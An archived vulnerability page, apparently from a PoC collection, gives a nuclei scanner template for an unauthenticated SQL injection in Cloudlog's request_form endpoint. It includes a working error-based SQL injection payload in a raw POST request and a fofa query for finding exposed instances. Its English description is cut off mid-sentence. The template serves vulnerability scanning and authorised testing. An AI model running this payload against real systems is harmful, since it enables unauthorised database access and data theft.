---
title: 'cloudlog-system-sqli: Cloudlog System - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Cloudlog System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/cloudlog-system-sqli.yaml
biupoc_url: https://poc.biu.life/ti/wi0U7Fgr5Kgf_HjA8kVywXQUVSrZQT6h1fU0BBrAEBCJ0N8dTJXzu1bT-DMdHC48-M7WLmucHCL0V6MK059XaVxZ1hc
references:
- https://github.com/advisories/GHSA-q386-hr8c-6vwg
- https://chiggerlor.substack.com/p/unauthenticated-sql-injection-in-9a3
- https://s4e.io/tools/cloudlog-sql-injection-7333
- https://pentest-tools.com/vulnerabilities-exploits/cloudlog-sql-injection_29290
- https://cert.kenet.or.ke/cve-2024-45999-cloudlog-sql-injection
- https://github.com/advisories/GHSA-qxv4-g9hq-r87f
- https://www.cvedetails.com/version/1843845/Magicbug-Cloudlog--.html
- https://github.com/projectdiscovery/nuclei-templates/issues/15275
---

# cloudlog-system-sqli: Cloudlog System - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wi0U7Fgr5Kgf_HjA8kVywXQUVSrZQT6h1fU0BBrAEBCJ0N8dTJXzu1bT-DMdHC48-M7WLmucHCL0V6MK059XaVxZ1hc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Cloudlog System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Unauthorised SQL injection vulnerability in the Cloudlog system interface request_form. In addition to being able to exploit the SQL injection vulnerability to obtain information from the database, unauthenticated remote attackers can also.

## PoC

```yaml
id: cloudlog-system-sqli

info:
  name: Cloudlog System - SQL Injection
  author: s4e-io
  severity: high
  description: |
    Unauthorised SQL injection vulnerability in the Cloudlog system interface request_form. In addition to being able to exploit the SQL injection vulnerability to obtain information from the database, unauthenticated remote attackers can also.
  reference:
    - https://github.com/wy876/POC/blob/main/Cloudlog/Cloudlog%E7%B3%BB%E7%BB%9Frequest_form%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: "Login - Cloudlog"
  tags: cloudlog,sqli,vuln

variables:
  num: "999999999"

http:
  - raw:
      - |
        POST /index.php/oqrs/request_form HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        station_id=1 AND (SELECT 2469 FROM(SELECT COUNT(*),CONCAT(0x7162716b71,md5({{num}}),0x7162716b71,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "A Database Error Occurred", "{{md5({{num}})}}")'
          - 'contains(content_type, "text/html")'
          - 'status_code == 500'
        condition: and
# digest: 4b0a00483046022100e722cce5a6218663d2bf22e30581503f33df16c5199e49c137330a2c6d37ee90022100dd2fb182ec408876f50d234b2e12d65d1f531440fe6025e88ccd8b3f20e87bbc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cloudlog-system-sqli-cloudlog-system-sql-injection.yaml`](../../pocs/2025/2025_cloudlog-system-sqli-cloudlog-system-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/cloudlog-system-sqli.yaml
- https://github.com/advisories/GHSA-q386-hr8c-6vwg
- https://chiggerlor.substack.com/p/unauthenticated-sql-injection-in-9a3
- https://s4e.io/tools/cloudlog-sql-injection-7333
- https://pentest-tools.com/vulnerabilities-exploits/cloudlog-sql-injection_29290
- https://cert.kenet.or.ke/cve-2024-45999-cloudlog-sql-injection
- https://github.com/advisories/GHSA-qxv4-g9hq-r87f
- https://www.cvedetails.com/version/1843845/Magicbug-Cloudlog--.html
- https://github.com/projectdiscovery/nuclei-templates/issues/15275
